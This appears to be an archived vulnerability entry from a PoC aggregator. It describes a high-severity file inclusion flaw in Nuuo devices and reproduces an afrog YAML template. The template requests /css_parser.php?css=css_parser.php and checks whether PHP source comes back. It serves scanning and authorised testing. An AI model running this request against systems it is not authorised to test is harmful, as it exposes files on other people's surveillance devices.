---
title: 'nuuo-file-inclusion: Nuuo file inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: nuuo-file-inclusion
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nuuo-file-inclusion.yaml
biupoc_url: https://poc.biu.life/ti/ykoAPgirYrSL2mG1C7i78N_q9nrpxOoPHTOAyoYdVz8OrEyJucgs2O8XUkzYr4_QpYs93-o
references:
- https://github.com/sh1inroot-alt/nuuo-file-inclusion
- https://www.exploit-db.com/exploits/40211
- https://beaglesecurity.com/blog/vulnerability/nuuo-nvrmini-local-file-disclosure.html
- https://www.zeroscience.mk/advisories/ZSL-2016-5350.html
- https://github.com/pedrib/PoC/blob/master/advisories/NUUO/nuuo_nvrmini_round2.mkd
- https://www.exploit-db.com/exploits/44794
- https://www.cvedetails.com/version/1281826/Nuuo-Nvrmini2-Firmware-2.4.2.html
---

# nuuo-file-inclusion: Nuuo file inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ykoAPgirYrSL2mG1C7i78N_q9nrpxOoPHTOAyoYdVz8OrEyJucgs2O8XUkzYr4_QpYs93-o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nuuo-file-inclusion
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nuuo 存在文件包含漏洞，攻击者可以通过构造恶意请求，包含任意文件，导致敏感信息泄露。

## PoC

```yaml
id: nuuo-file-inclusion

info:
  name: Nuuo file inclusion
  author: "2357000166"
  severity: high
  verified: true
  description: |-
    Nuuo 存在文件包含漏洞，攻击者可以通过构造恶意请求，包含任意文件，导致敏感信息泄露。
  tags: nuuo,file-inclusion
  created: 2024/06/25

rules:
  r0:
    request:
      method: GET
      path: /css_parser.php?css=css_parser.php
    expression: response.status == 200 && response.headers["content-type"] == "text/css" && response.body.bcontains(b"$_GET['css']")
expression: r0()
```

独立文件：[`pocs/2025/2025_nuuo-file-inclusion-nuuo-file-inclusion.yaml`](../../pocs/2025/2025_nuuo-file-inclusion-nuuo-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nuuo-file-inclusion.yaml
- https://github.com/sh1inroot-alt/nuuo-file-inclusion
- https://www.exploit-db.com/exploits/40211
- https://beaglesecurity.com/blog/vulnerability/nuuo-nvrmini-local-file-disclosure.html
- https://www.zeroscience.mk/advisories/ZSL-2016-5350.html
- https://github.com/pedrib/PoC/blob/master/advisories/NUUO/nuuo_nvrmini_round2.mkd
- https://www.exploit-db.com/exploits/44794
- https://www.cvedetails.com/version/1281826/Nuuo-Nvrmini2-Firmware-2.4.2.html
